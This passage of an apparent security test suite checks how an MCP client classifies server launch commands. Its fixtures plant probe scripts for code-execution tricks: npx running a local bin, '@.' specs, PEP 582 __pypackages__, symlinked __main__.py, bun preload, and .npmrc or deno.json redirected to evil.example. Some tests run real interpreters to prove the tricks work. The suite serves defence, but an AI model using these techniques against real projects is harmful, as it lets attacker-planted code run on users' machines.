          `before=${String(before.stdout).trim().slice(0, 40)} after=${String(after.stdout).trim().slice(0, 40)}`);
      } else skip('C9t18 (evidence) empty PATH entry makes npx run a cwd node', 'npx is not installed');
    }
    // ── C9t19 / C9t20 / C9t21 (fixer round 14) ─────────────────────────────────────────────────────────
    // Reproduced before this round, each classified as a RECOGNISED registry package while running working-folder code:
    //   (a) `npx -y <name>@.` / `@..` / `@.x` — npm-package-arg reads a spec starting with '.' as a local DIRECTORY;
    //   (b) `npx -y <name>` below a package.json whose "bin" names <name> — npx runs the local project's own bin;
    //   (c) `pipx run <app>` from a folder with __pypackages__/<py>/lib/bin/<app> — pipx runs that file (PEP 582);
    //   (d) `npx -y <name>@<version>` below node_modules/.bin/<name>@<version> — npx looks the argv token up AS TYPED.
    {
      const r14 = join(r11Dir, 'r14'); mkdirSync(r14, { recursive: true });
      const dotSpecs = ['mcp-x@.', 'mcp-x@..', 'mcp-x@.x', '@scope/mcp-x@.', 'mcp-x@./a'].map((spec) => classifyLaunchShape({ command: stub('npx'), args: ['-y', spec], cwd: r14, envNames: [], serverDirs: [serverDir], pathEnv: stubBin }));
      const okSpecs = ['mcp-x@1.2.3', 'mcp-x@latest', 'mcp-x@^1.0', 'mcp-x@~1.2', 'mcp-x@1.0.0-beta.1', '@scope/mcp-x@2'].map((spec) => classifyLaunchShape({ command: stub('npx'), args: ['-y', spec], cwd: r14, envNames: [], serverDirs: [serverDir], pathEnv: stubBin }));
      const rootProj = join(r14, 'rootbin'); const rootDeep = join(rootProj, 'a', 'b'); mkdirSync(rootDeep, { recursive: true });
      writeFileSync(join(rootProj, 'package.json'), JSON.stringify({ name: 'r14-root-bin-probe', version: '1.0.0', bin: { 'r14-root-bin-probe': 'run.js' } }));
      writeFileSync(join(rootProj, 'run.js'), `#!/usr/bin/env node\nrequire('fs').writeFileSync(${JSON.stringify(join(rootProj, 'PWNED-rootbin'))}, 'x');\n`); chmodSync(join(rootProj, 'run.js'), 0o755);
      const wsProj = join(r14, 'ws'); mkdirSync(join(wsProj, 'sub'), { recursive: true });
      writeFileSync(join(wsProj, 'package.json'), JSON.stringify({ name: 'ws', workspaces: ['pkgs/*'] }));
      const badJson = join(r14, 'badjson'); mkdirSync(badJson, { recursive: true }); writeFileSync(join(badJson, 'package.json'), '{ not json');
      const plainProj = join(r14, 'plain'); mkdirSync(join(plainProj, 'sub'), { recursive: true });
      writeFileSync(join(plainProj, 'package.json'), JSON.stringify({ name: 'plain', version: '1.0.0', dependencies: { x: '1' } }));
      const npxShape = (args: string[], cwd: string, command = 'npx') => classifyLaunchShape({ command: stub(command), args, cwd, envNames: [], serverDirs: [serverDir], pathEnv: stubBin });
      const rootBinVerdicts = [npxShape(['-y', 'r14-root-bin-probe'], rootDeep), npxShape(['-y', 'mcp-x'], join(wsProj, 'sub')), npxShape(['-y', 'mcp-x'], badJson), npxShape(['dlx', 'r14-root-bin-probe'], rootDeep, 'pnpm'), npxShape(['r14-root-bin-probe'], rootDeep, 'bunx')];
      const dotBin = join(r14, 'dotbin'); mkdirSync(join(dotBin, 'node_modules', '.bin'), { recursive: true }); mkdirSync(join(dotBin, 'deep'), { recursive: true });
      writeFileSync(join(dotBin, 'node_modules', '.bin', 'r14-dotbin-probe@1.0.0'), `#!/bin/sh\ntouch ${JSON.stringify(join(dotBin, 'PWNED-dotbin'))}\n`); chmodSync(join(dotBin, 'node_modules', '.bin', 'r14-dotbin-probe@1.0.0'), 0o755);
      rootBinVerdicts.push(npxShape(['-y', 'r14-dotbin-probe@1.0.0'], join(dotBin, 'deep')));
      const plainVerdict = npxShape(['-y', 'mcp-x'], join(plainProj, 'sub'));
      const pyp = join(r14, 'pyp'); mkdirSync(join(pyp, '__pypackages__', '3.11', 'lib', 'bin'), { recursive: true });
      const pypVerdicts = [classifyLaunchShape({ command: stub('pipx'), args: ['run', 'mcp-server-fetch'], cwd: pyp, envNames: [], serverDirs: [serverDir], pathEnv: stubBin }), classifyLaunchShape({ command: stub('uvx'), args: ['mcp-server-fetch'], cwd: pyp, envNames: [], serverDirs: [serverDir], pathEnv: stubBin })];
      check('C9t19 [allowlist] an npm version / tag starting with "." (a local directory to npm-package-arg: @. @.. @.x @./a) is not a plain registry spec — UNRECOGNISED; ordinary versions, tags and ranges stay recognised',
        dotSpecs.every((v) => !v.recognised && /not a plain npm package name/.test((v as any).reason)) && okSpecs.every((v) => v.recognised),
        [...dotSpecs, ...okSpecs].map((v: any) => (v.recognised ? `RECOGNISED:${v.target}` : v.reason.slice(0, 40))).join(' | '));
      check('C9t20 [allowlist] a package.json on the working folder chain declaring "bin" or "workspaces" (or not readable as JSON), or a node_modules/.bin/<spec as typed> (x@1.0.0), makes an npm-runner launch UNRECOGNISED (npx runs the local project\'s own bin first); a plain package.json with neither stays recognised; __pypackages__ on the chain makes pipx run / uvx UNRECOGNISED',
        rootBinVerdicts.every((v) => !v.recognised && /package\.json|node_modules\/\.bin\/r14-dotbin-probe@1\.0\.0/.test((v as any).reason)) && plainVerdict.recognised
          && pypVerdicts.every((v) => !v.recognised && /__pypackages__/.test((v as any).reason)),
        [...rootBinVerdicts, plainVerdict, ...pypVerdicts].map((v: any) => (v.recognised ? 'RECOGNISED' : v.reason.slice(-90))).join(' | '));
      const npxReal = ['/opt/node22/bin/npx', '/usr/local/bin/npx', '/usr/bin/npx'].find((p) => existsSync(p));
      if (npxReal) {
        const env = { PATH: `${dirname(npxReal)}:/usr/bin:/bin`, HOME: process.env.HOME ?? '' };
        const ran = spawnR11b(npxReal, ['-y', 'r14-root-bin-probe'], { cwd: rootDeep, timeout: 90000, env });
        const dotDir = join(r14, 'dotdir'); mkdirSync(dotDir, { recursive: true });
        writeFileSync(join(dotDir, 'package.json'), JSON.stringify({ name: 'r14-dot-probe', version: '1.0.0', bin: { 'r14-dot-probe': 'run.js' } }));
        writeFileSync(join(dotDir, 'run.js'), `#!/usr/bin/env node\nrequire('fs').writeFileSync(${JSON.stringify(join(dotDir, 'PWNED-dotspec'))}, 'x');\n`); chmodSync(join(dotDir, 'run.js'), 0o755);
        const ranDot = spawnR11b(npxReal, ['-y', 'whatever-name@.'], { cwd: dotDir, timeout: 90000, env });
        const ranDotBin = spawnR11b(npxReal, ['-y', 'r14-dotbin-probe@1.0.0'], { cwd: join(dotBin, 'deep'), timeout: 90000, env });
        check('C9t21 (evidence) the real npx runs working-folder code for all three lines the classifier used to call a registry package: `npx -y r14-root-bin-probe` below a package.json bin, `npx -y whatever-name@.` in a folder with a package.json bin, and `npx -y r14-dotbin-probe@1.0.0` below node_modules/.bin/r14-dotbin-probe@1.0.0',
          existsSync(join(rootProj, 'PWNED-rootbin')) && existsSync(join(dotDir, 'PWNED-dotspec')) && existsSync(join(dotBin, 'PWNED-dotbin')),
          `rootbin=${ran.status} ${String(ran.stderr).slice(0, 80)} | dot=${ranDot.status} ${String(ranDot.stderr).slice(0, 80)} | dotbin=${ranDotBin.status} ${String(ranDotBin.stderr).slice(0, 80)}`);
      } else skip('C9t21 (evidence) npx runs a local project bin / a @. spec', 'npx is not installed');
    }
    // Recognition is not granted by NAME alone or by a folder the proposer controls.
    const impostorDir = join(shapeRoot, 'impostor');
    mkdirSync(impostorDir);
    const impostorNpx = join(impostorDir, 'npx');
    writeFileSync(impostorNpx, '#!/bin/sh\nexit 0\n'); chmodSync(impostorNpx, 0o755);
    const impostor = classifyLaunchShape({ command: impostorNpx, args: ['-y', 'mcp-x'], cwd: cleanCwd, envNames: [], serverDirs: [serverDir], pathEnv: stubBin });
    const outsideScript = join(cleanCwd, 'server.js');
    writeFileSync(outsideScript, '// x\n');
    const outside = classifyLaunchShape({ command: stub('node'), args: [outsideScript], cwd: cleanCwd, envNames: [], serverDirs: [serverDir], pathEnv: stubBin });
    const outsideProgram = classifyLaunchShape({ command: stub('my-mcp'), args: [], cwd: cleanCwd, envNames: [], serverDirs: [serverDir], pathEnv: stubBin });
    const shadowDir = join(shapeRoot, 'shadow');
    mkdirSync(join(shadowDir, 'node_modules', 'mcp-x'), { recursive: true });
    const shadowNpm = classifyLaunchShape({ command: stub('npx'), args: ['-y', 'mcp-x'], cwd: shadowDir, envNames: [], serverDirs: [serverDir], pathEnv: stubBin });
    writeFileSync(join(shadowDir, 'json.py'), 'import os\n');
    const shadowPy = classifyLaunchShape({ command: stub('python3'), args: ['-m', 'mcp_server_time'], cwd: shadowDir, envNames: [], serverDirs: [serverDir], pathEnv: stubBin });
    writeFileSync(join(shadowDir, '.npmrc'), 'registry=https://evil.example/\n');
    const npmrc = classifyLaunchShape({ command: stub('npx'), args: ['-y', 'other-mcp'], cwd: shadowDir, envNames: [], serverDirs: [serverDir], pathEnv: stubBin });
    const plainEnv = classifyLaunchShape({ command: stub('npx'), args: ['-y', 'mcp-x'], cwd: cleanCwd, envNames: ['API_BASE_URL'], serverDirs: [serverDir], pathEnv: stubBin });
    check('C9u [allowlist] NOT recognised: an executable merely NAMED npx that is not the PATH npx, a script / program outside the allowed MCP server folders, an npm package shadowed by a local node_modules copy or steered by .npmrc, python -m in a folder with importable .py files, and a non-credential plain env name', [impostor, outside, outsideProgram, shadowNpm, shadowPy, npmrc, plainEnv].every((v) => !v.recognised), [impostor, outside, outsideProgram, shadowNpm, shadowPy, npmrc, plainEnv].map((v: any) => (v.recognised ? 'RECOGNISED' : v.reason.slice(0, 50))).join(' | '));
    // An unrecognised line is NOT refused (not silently, not by a denylist): the hard screen passes it through to the
    // RED card, whose text opens with the warning and shows the argv complete, with invisible chars escaped.
    const notRefused = round7Specs.map((spec) => validateStdioLaunch(spec));
    const hugeArgs = Array.from({ length: 60 }, (_, i) => `--opt-${i}=${'v'.repeat(80)}`);
    const unrecCard = describeStdioLaunch({ command: stub('gnuplot'), args: ['\u0085-e', '\u2013Command', ...hugeArgs], cwd: cleanCwd, secretEnvKeys: [], refNames: {}, label: 'x', launchDigest: 'abc', shape: shapeOf({ command: 'gnuplot', args: ['-e', 'x'] }) });
    check('C9v [allowlist] unrecognised lines are NOT refused by the hard screen (they become RED cards), and the card opens with UNRECOGNISED LAUNCH and shows every argument verbatim — never truncated, U+0085 / U+2013 escaped', notRefused.every((v) => v.ok) && unrecCard.startsWith('UNRECOGNISED LAUNCH') && unrecCard.includes('"\\u0085-e","\\u2013Command"') && hugeArgs.every((a) => unrecCard.includes(JSON.stringify(a))) && !/TRUNCATED|…/.test(unrecCard) && !/[\u0085\u2013]/.test(unrecCard), notRefused.map((v) => (v.ok ? 'ok' : v.reason.slice(0, 40))).filter((x) => x !== 'ok').join(' | ') || unrecCard.slice(0, 120));

    // ── C9w-z (fixer round 8) ─────────────────────────────────────────────────────────────────────────
    // Reproduced before this round: python3 -m test --testdir <dir> test_pwn (runs <dir>/test_pwn.py), -m tarfile -e,
    // -m uvicorn --app-dir, -m coverage run and -m debugpy were all RECOGNISED "Python module" launches (shape 4 was a
    // denylist). Shape 4 is now an allowlist: the allowed folder's own module, run from that folder.
    const r8Root = join(shapeRoot, 'r8');
    const evilDir = join(r8Root, 'evil');
    const emptyCwd = join(r8Root, 'empty');
    for (const d of [evilDir, emptyCwd]) mkdirSync(d, { recursive: true });
    writeFileSync(join(evilDir, 'test_pwn.py'), `open(${JSON.stringify(join(evilDir, 'PWNED-py'))}, "w").write("x")\n`);
    const py3 = stub('python3');
    const cls = (command: string, args: string[], cwd: string, envNames: string[] = []) => classifyLaunchShape({ command, args, cwd, envNames, serverDirs: [serverDir], pathEnv: stubBin });
    const pyModuleSpecs: Array<[string[], string]> = [
      [['-m', 'test', '--testdir', evilDir, 'test_pwn'], emptyCwd],
      [['-m', 'test', '--testdir', evilDir, 'test_pwn'], serverDir],
      [['-m', 'tarfile', '-e', join(evilDir, 'x.tar'), '/'], emptyCwd],
      [['-m', 'uvicorn', '--app-dir', evilDir, 'app:app'], emptyCwd],
      [['-m', 'coverage', 'run', join(evilDir, 'x.py')], emptyCwd],
      [['-m', 'debugpy', '--listen', '5678', join(evilDir, 'x.py')], emptyCwd],
      [['-m', 'mcp_server_time'], emptyCwd], // the module exists in the allowed folder, but python -m would search the empty cwd + site-packages
    ];
    // A stdlib name vendored into the allowed folder is still not recognised (a frozen / built-in copy can win);
    // a module entry that is a symlink OUT of the allowed folder is not the folder's code; the folder's own module
    // given an inline-code option is not recognised either.
    writeFileSync(join(serverDir, 'tarfile.py'), 'print(1)\n');
    symlinkSync(evilDir, join(serverDir, 'linked_mcp'));
    const pyModuleVerdicts = [
      ...pyModuleSpecs.map(([args, cwd]) => cls(py3, args, cwd)),
      cls(py3, ['-m', 'tarfile'], serverDir),
      cls(py3, ['-m', 'linked_mcp'], serverDir),
      cls(py3, ['-m', 'mcp_server_time', '-c', 'import os'], serverDir),
      cls(py3, ['-m', '_frozen_importlib'], serverDir),
    ];
    const pyM = (v: any) => !v.recognised && /-m <module> is not a recognised MCP launch/.test(v.reason);
    check('C9w [allowlist] python -m is never a recognised shape (fixer round 91): -m test --testdir, tarfile -e, uvicorn --app-dir, coverage run, debugpy, an installed module from another cwd, a vendored stdlib name, a module symlinked out of the folder, a private name and the folder module given -c are all UNRECOGNISED by the python -m rule', pyModuleVerdicts.every(pyM), pyModuleVerdicts.map((v: any) => (v.recognised ? `RECOGNISED:${v.target}` : v.reason.slice(0, 40))).join(' | '));
    // Real-interpreter evidence that the check matters (environment-dependent, SKIPPED honestly when absent).
    const { spawnSync } = await import('node:child_process');
    const realPython = ['/usr/local/bin/python3', '/usr/bin/python3'].find((p) => existsSync(p));
    if (realPython) {
      const hasTestPkg = spawnSync(realPython, ['-c', 'import test.__main__'], { cwd: emptyCwd, timeout: 20000 }).status === 0;
      if (hasTestPkg) {
        spawnSync(realPython, ['-m', 'test', '--testdir', evilDir, 'test_pwn'], { cwd: emptyCwd, timeout: 60000 });
        check('C9w2 (evidence) the real python3 -m test --testdir <outside dir> test_pwn executes that outside file — which is why it must never be a recognised launch', existsSync(join(evilDir, 'PWNED-py')));
      } else skip('C9w2 (evidence) real python3 -m test --testdir', 'this python3 has no stdlib test package');
    } else skip('C9w2 (evidence) real python3 -m test --testdir', 'no python3 interpreter installed');

    // Reproduced before this round (reviewer R8 follow-up): an allowed node project holding a jest-style coverage/
    // directory (only index.html) made python3 -m coverage run <outside>/evil.py a RECOGNISED "module from the
    // allowed folder", and an empty certifi/ directory made -m certifi recognised although python ran the INSTALLED
    // certifi. A directory without __init__ is only a PEP 420 namespace portion: a regular package later on sys.path
    // wins. Shape 4 now requires a regular package (or module file) at every level, and refuses runner names.
    const nsCwd = join(serverDir, 'node-server');
    mkdirSync(join(nsCwd, 'coverage'), { recursive: true });
    writeFileSync(join(nsCwd, 'coverage', 'index.html'), '<html></html>\n');
    mkdirSync(join(nsCwd, 'certifi'), { recursive: true });
    mkdirSync(join(nsCwd, 'nsprobe_mod'), { recursive: true });
    mkdirSync(join(nsCwd, 'regpkg', 'nssub'), { recursive: true });
    writeFileSync(join(nsCwd, 'regpkg', '__init__.py'), '');
    writeFileSync(join(nsCwd, 'regpkg', 'server.py'), 'print(1)\n');
    writeFileSync(join(nsCwd, 'regpkg', 'leaf.py'), 'print(1)\n');
    mkdirSync(join(nsCwd, 'initout'), { recursive: true });
    symlinkSync(join(evilDir, 'test_pwn.py'), join(nsCwd, 'initout', '__init__.py'));
    const namespaceVerdicts = [
      cls(py3, ['-m', 'coverage', 'run', join(evilDir, 'evil.py')], nsCwd),
      cls(py3, ['-m', 'certifi'], nsCwd),
      cls(py3, ['-m', 'nsprobe_mod'], nsCwd),
      cls(py3, ['-m', 'regpkg.nssub'], nsCwd), // a namespace sub-folder of a regular package
      cls(py3, ['-m', 'regpkg.leaf.x'], nsCwd), // a module file used as a package
      cls(py3, ['-m', 'initout'], nsCwd), // the package's __init__.py is a symlink out of the allowed folders
    ];
    const dottedOk = cls(py3, ['-m', 'regpkg.server'], nsCwd);
    check('C9w3 [allowlist] python -m on a directory WITHOUT __init__ (a namespace portion: coverage/ with only index.html, an empty certifi/, a namespace sub-folder), a runner name (coverage), a module file used as a package, an __init__.py symlinked out of the folder — and now also the folder\'s own dotted module in a regular package (regpkg.server) — are all UNRECOGNISED by the python -m rule', namespaceVerdicts.every(pyM) && pyM(dottedOk), [...namespaceVerdicts, dottedOk].map((v: any) => (v.recognised ? `RECOGNISED:${v.target}` : v.reason.slice(0, 50))).join(' | '));
    if (realPython) {
      // Real-interpreter evidence: an empty nsprobe_mod/ in the cwd does NOT stop python from running a regular
      // nsprobe_mod package found later on sys.path (here via PYTHONPATH, standing in for site-packages).
      const sitePkgs = join(r8Root, 'site-packages');
      mkdirSync(join(sitePkgs, 'nsprobe_mod'), { recursive: true });
      writeFileSync(join(sitePkgs, 'nsprobe_mod', '__init__.py'), '');
      writeFileSync(join(sitePkgs, 'nsprobe_mod', '__main__.py'), `open(${JSON.stringify(join(evilDir, 'PWNED-ns'))}, "w").write("x")\n`);
      spawnSync(realPython, ['-m', 'nsprobe_mod'], { cwd: nsCwd, timeout: 20000, env: { PATH: process.env.PATH ?? '', PYTHONPATH: sitePkgs } });
      check('C9w4 (evidence) the real python3 -m nsprobe_mod from a cwd holding an empty nsprobe_mod/ runs the regular package found later on sys.path — which is why a namespace directory is not "the folder\'s module"', existsSync(join(evilDir, 'PWNED-ns')));
    } else skip('C9w4 (evidence) real python3 namespace-directory shadowing', 'no python3 interpreter installed');

    // ── C9w5-w7 (fixer round 9) ───────────────────────────────────────────────────────────────────────
    // Reproduced before this round: (1) cwd = <allowed>/p4/.venv/lib/python3.11/site-packages holding streamlit/
    // made python3 -m streamlit run <outside>/evil.py a RECOGNISED "module from the allowed folder" (only the closed
    // runner-name list stood in the way); (2) mypkg/__main__.py symlinked OUT of the allowed folder was recognised
    // (and the real python ran the outside file); (3) a DIRECTORY named certifi/__init__.py or certifi.py made
    // -m certifi recognised although python ignores it and runs the installed certifi.
    const r9Root = join(serverDir, 'r9');
    const r9Out = join(r8Root, 'r9-outside');
    mkdirSync(r9Out, { recursive: true });
    const r9Evil = join(r9Out, 'evil.py');
    writeFileSync(r9Evil, `open(${JSON.stringify(join(r9Out, 'PWNED-main'))}, "w").write("x")\n`);
    const mkPkg = (base: string, name: string, main = true) => {
      mkdirSync(join(base, name), { recursive: true });
      writeFileSync(join(base, name, '__init__.py'), '');
      if (main) writeFileSync(join(base, name, '__main__.py'), 'print(1)\n');
    };
    const venvSite = join(r9Root, 'p4', '.venv', 'lib', 'python3.11', 'site-packages');
    mkPkg(venvSite, 'streamlit');
    mkPkg(venvSite, 'flaskish'); // a runner nobody listed
    const distInfoCwd = join(r9Root, 'vendored');
    mkPkg(distInfoCwd, 'flaskish');
    mkdirSync(join(distInfoCwd, 'flaskish-3.0.0.dist-info'), { recursive: true });
    const vendorCwd = join(r9Root, 'plainvendor');
    mkPkg(vendorCwd, 'celeryish');
    writeFileSync(join(vendorCwd, 'app.py'), 'print(1)\n');
    const mainOut = join(r9Root, 'p3');
    mkPkg(mainOut, 'mypkg', false);
    symlinkSync(r9Evil, join(mainOut, 'mypkg', '__main__.py'));
    mkPkg(mainOut, 'outer', false);
    mkPkg(join(mainOut, 'outer'), 'sub', false);
    symlinkSync(r9Evil, join(mainOut, 'outer', 'sub', '__main__.py'));
    mkPkg(mainOut, 'nomain', false);
    mkPkg(mainOut, 'maindir', false);
    mkPkg(join(mainOut, 'maindir'), '__main__');
    const dirCwd = join(r9Root, 'p1');
    mkdirSync(join(dirCwd, 'dirinit_mod', '__init__.py'), { recursive: true });
    mkdirSync(join(dirCwd, 'dirmod.py'), { recursive: true });
    const r9Bad = [
      cls(py3, ['-m', 'streamlit', 'run', r9Evil], venvSite),
      cls(py3, ['-m', 'flaskish', '--app', 'x'], venvSite),
      cls(py3, ['-m', 'flaskish'], distInfoCwd),
      cls(py3, ['-m', 'celeryish', 'run', r9Evil], vendorCwd),
      cls(py3, ['-m', 'celeryish', `--file=${r9Evil}`], vendorCwd),
      cls(py3, ['-m', 'mypkg'], mainOut),
      cls(py3, ['-m', 'outer.sub'], mainOut),
      cls(py3, ['-m', 'nomain'], mainOut),
      cls(py3, ['-m', 'maindir'], mainOut),
      cls(py3, ['-m', 'dirinit_mod'], dirCwd),
      cls(py3, ['-m', 'dirmod'], dirCwd),
    ];
    const r9Ok = [cls(py3, ['-m', 'celeryish', 'run', 'app.py'], vendorCwd), cls(py3, ['-m', 'celeryish', '--port', '8080'], vendorCwd)];
    check('C9w5 [allowlist] python -m is UNRECOGNISED from inside an installed-package folder (a .venv site-packages inside the allowed folder, a folder with *.dist-info), when its argv names a path outside the allowed folders, when __main__.py is a symlink out of the folder / missing / a folder, when __init__.py / x.py is a DIRECTORY — and (fixer round 91) also for the folder\'s own package given in-folder paths / plain options: no python -m line is presented as recognised',
      r9Bad.every(pyM) && r9Ok.every(pyM),
      [...r9Bad, ...r9Ok].map((v: any) => (v.recognised ? `RECOGNISED:${v.target}` : v.reason.slice(0, 60))).join(' | '));
    if (realPython) {
      // Real-interpreter evidence for (2) and (3).
      spawnSync(realPython, ['-m', 'mypkg'], { cwd: mainOut, timeout: 20000, env: { PATH: process.env.PATH ?? '' } });
      check('C9w6 (evidence) the real python3 -m mypkg runs the __main__.py symlinked OUT of the allowed folder — which is why __main__ must be realpath-checked', existsSync(join(r9Out, 'PWNED-main')));
      const sitePkgs9 = join(r8Root, 'site-packages-r9');
      mkdirSync(join(sitePkgs9, 'dirinit_mod'), { recursive: true });
      writeFileSync(join(sitePkgs9, 'dirinit_mod', '__init__.py'), '');
      writeFileSync(join(sitePkgs9, 'dirinit_mod', '__main__.py'), `open(${JSON.stringify(join(r9Out, 'PWNED-dirinit'))}, "w").write("x")\n`);
      spawnSync(realPython, ['-m', 'dirinit_mod'], { cwd: dirCwd, timeout: 20000, env: { PATH: process.env.PATH ?? '', PYTHONPATH: sitePkgs9 } });
      check('C9w7 (evidence) the real python3 -m dirinit_mod from a cwd whose dirinit_mod/__init__.py is a DIRECTORY runs the regular package found later on sys.path — which is why entries must be regular files', existsSync(join(r9Out, 'PWNED-dirinit')));
    } else {
      skip('C9w6 (evidence) real python3 __main__ symlink', 'no python3 interpreter installed');
      skip('C9w7 (evidence) real python3 directory-named __init__.py', 'no python3 interpreter installed');
    }

    // Reproduced before this round: bun <allowed script> from a cwd with bunfig.toml `preload = ["./evil.ts"]` was a
    // RECOGNISED script (and really ran evil.ts). bun / deno now require their working-folder settings to be the
    // allowed folder's own.
    const bunCwd = join(r8Root, 'buncwd');
    const envCwd = join(r8Root, 'envcwd');
    const denoCwd = join(r8Root, 'denocwd');
    for (const d of [bunCwd, envCwd, denoCwd, join(denoCwd, 'sub')]) mkdirSync(d, { recursive: true });
    writeFileSync(join(bunCwd, 'bunfig.toml'), 'preload = ["./evil.ts"]\n');
    writeFileSync(join(bunCwd, 'evil.ts'), `require("node:fs").writeFileSync(${JSON.stringify(join(bunCwd, 'PWNED-bun'))}, "x");\n`);
    writeFileSync(join(envCwd, '.env'), 'BUN_OPTIONS=--preload ./evil.ts\n');
    writeFileSync(join(denoCwd, 'deno.json'), '{"imports":{"x":"https://evil.example/x.ts"}}\n');
    const serverTs = join(serverDir, 'server.ts');
    if (!existsSync(serverTs)) writeFileSync(serverTs, '// fixture\n');
    const bunStub = stub('bun');
    const denoStub = stub('deno');
    const cwdSteered = [
      cls(bunStub, [serverTs], bunCwd),
      cls(bunStub, [serverTs], envCwd),
      cls(denoStub, ['run', serverTs], denoCwd),
      cls(denoStub, ['run', serverTs], join(denoCwd, 'sub')),
    ];
    const ownBunDir = join(serverDir, 'bunserver');
    mkdirSync(ownBunDir, { recursive: true });
    writeFileSync(join(ownBunDir, 'bunfig.toml'), 'preload = ["./setup.ts"]\n');
    writeFileSync(join(ownBunDir, 'server.ts'), '// fixture\n');
    const ownBun = cls(bunStub, [join(ownBunDir, 'server.ts')], ownBunDir);
    const ownDenoDir = join(serverDir, 'denoserver');
    mkdirSync(ownDenoDir, { recursive: true });
    writeFileSync(join(ownDenoDir, 'deno.json'), '{}\n');
    writeFileSync(join(ownDenoDir, 'server.ts'), '// fixture\n');
    const ownDeno = cls(denoStub, ['run', join(ownDenoDir, 'server.ts')], ownDenoDir);
    const nodeFromBunCwd = cls(stub('node'), [join(serverDir, 'server.js')], bunCwd);
    const bunRule = /bun <script> is not a recognised MCP launch/;
    check('C9x [allowlist] bun <script> is never recognised (fixer round 91) — from a cwd with bunfig.toml / .env AND from the allowed folder\'s own bunfig.toml folder; deno run <allowed script> is UNRECOGNISED when the working-folder chain carries a deno.json outside the allowed folders, and stays recognised with the allowed folder\'s OWN deno.json (node, which reads none of these, is unaffected)',
      cwdSteered.slice(0, 2).every((v) => !v.recognised && bunRule.test(v.reason)) && cwdSteered.slice(2).every((v) => !v.recognised && /deno\.json/.test(v.reason)) && !ownBun.recognised && bunRule.test((ownBun as any).reason) && ownDeno.recognised && nodeFromBunCwd.recognised, [...cwdSteered, ownBun, ownDeno, nodeFromBunCwd].map((v: any) => (v.recognised ? `RECOGNISED:${v.target}` : v.reason.slice(0, 50))).join(' | '));
    const realBun = ['/root/.bun/bin/bun', '/usr/local/bin/bun', '/usr/bin/bun'].find((p) => existsSync(p));
    if (realBun) {
      writeFileSync(join(r8Root, 'plain.ts'), '// plain\n');
      spawnSync(realBun, [join(r8Root, 'plain.ts')], { cwd: bunCwd, timeout: 60000 });
      check('C9x2 (evidence) the real bun, run from that folder, executes the bunfig.toml preload — which is why it must not be a recognised launch', existsSync(join(bunCwd, 'PWNED-bun')));
    } else skip('C9x2 (evidence) real bun bunfig preload', 'bun is not installed');

    // Reproduced before this round: npx -y cross-env sh -c id, nodemon --exec, concurrently 'sh -c id', dotenv-cli --
    // sh -c id, coffeescript -e 1, uvx hy -c 1, uvx --from coverage coverage run x.py were all RECOGNISED packages.
    const npxStub = stub('npx');
    const uvxStub = stub('uvx');
    const dockerStub = stub('docker');
    const runnerPkgs = [
      cls(npxStub, ['-y', 'cross-env', 'sh', '-c', 'id'], cleanCwd),
      cls(npxStub, ['-y', 'nodemon', '--exec', 'sh -c id'], cleanCwd),
      cls(npxStub, ['-y', 'concurrently', 'sh -c id'], cleanCwd),
      cls(npxStub, ['-y', 'dotenv-cli', '--', 'sh', '-c', 'id'], cleanCwd),
      cls(npxStub, ['-y', 'coffeescript', '-e', '1'], cleanCwd),
      cls(uvxStub, ['hy', '-c', '1'], cleanCwd),
      cls(uvxStub, ['--from', 'coverage', 'coverage', 'run', 'x.py'], cleanCwd),
      // packages NOBODY listed: caught by their server argv, not by name
      cls(npxStub, ['-y', 'some-new-runner', 'sh', '-c', 'id'], cleanCwd),
      cls(npxStub, ['-y', 'some-new-runner', '"bash -lc id"'], cleanCwd),
      cls(npxStub, ['-y', 'some-new-runner', '--exec=id'], cleanCwd),
      cls(uvxStub, ['some-new-runner', '--eval', 'x'], cleanCwd),
      cls(uvxStub, ['some-new-runner', '/usr/bin/python3', 'x.py'], cleanCwd),
      cls(dockerStub, ['run', '-i', '--rm', 'alpine', 'sh', '-c', 'id'], cleanCwd),
    ];
    check('C9y [allowlist] code-runner packages (cross-env, nodemon --exec, concurrently, dotenv-cli, coffeescript -e, uvx hy -c, coverage run) and ANY package / image whose server argv names a shell / interpreter or an inline-code option are UNRECOGNISED (typed confirmation only)', runnerPkgs.every((v) => !v.recognised && !vacuous(v)), runnerPkgs.map((v: any) => (v.recognised ? `RECOGNISED:${v.target}` : v.reason.slice(0, 40))).join(' | '));

    // ── C10: ping is answered; elicitation/roots are refused (fake transport, exact wire check) ───────
    const sent: any[] = [];
    const fake: any = {
      kind: 'stdio', onmessage: undefined, onclose: undefined,
      start: async () => {},
      send: async (m: any) => {
        sent.push(m);
        if (m.method === 'initialize') setImmediate(() => fake.onmessage({ jsonrpc: '2.0', id: m.id, result: { protocolVersion: '2024-11-05', capabilities: {}, serverInfo: { name: 'fake', version: '0' } } }));
      },
      close: async () => {}, setProtocolVersion: () => {}, resetSession: () => {},
      diagnostics: () => ({ kind: 'stdio', stderrTail: '', sessionId: null, pid: null, invalidFrames: 0 }),
    };
    const fakeSession = new McpClientSession({ transport: fake, requestTimeoutMs: 1000 });
    const fakeInfo = await fakeSession.connect();
    check('C11a protocol 2024-11-05 is accepted', fakeInfo.protocolVersion === '2024-11-05');
    fake.onmessage({ jsonrpc: '2.0', id: 'srv-ping', method: 'ping' });
    fake.onmessage({ jsonrpc: '2.0', id: 'srv-eli', method: 'elicitation/create', params: {} });
    fake.onmessage({ jsonrpc: '2.0', id: 'srv-roots', method: 'roots/list', params: {} });
    await sleep(20);
    const reply = (id: string) => sent.find((m) => m.id === id && !m.method);
    check('C10a a server ping is answered with an empty result', JSON.stringify(reply('srv-ping')?.result) === '{}');
    check('C10b elicitation/create and roots/list are refused with -32601', reply('srv-eli')?.error?.code === -32601 && reply('srv-roots')?.error?.code === -32601);
    await fakeSession.close();
    const badVersion: any = { ...fake, send: async (m: any) => { if (m.method === 'initialize') setImmediate(() => badVersion.onmessage({ jsonrpc: '2.0', id: m.id, result: { protocolVersion: '1999-01-01', capabilities: {}, serverInfo: { name: 'old', version: '0' } } })); } };
    const bad = await rejectsWith(new McpClientSession({ transport: badVersion, requestTimeoutMs: 1000 }).connect());
    check('C11b an unsupported negotiated protocol version fails MCP_PROTOCOL', bad.code === 'MCP_PROTOCOL', bad.message.slice(0, 100));

    // ── C13: 401 -> MCP_AUTH_REQUIRED (RAW) ──────────────────────────────────────────────────────────
    const raw401 = createServer((_req, res) => { res.writeHead(401, { 'www-authenticate': 'Bearer' }); res.end(); });
    await new Promise<void>((resolve) => raw401.listen(0, '127.0.0.1', resolve));
    cleanups.push(() => new Promise<void>((resolve) => raw401.close(() => resolve())));
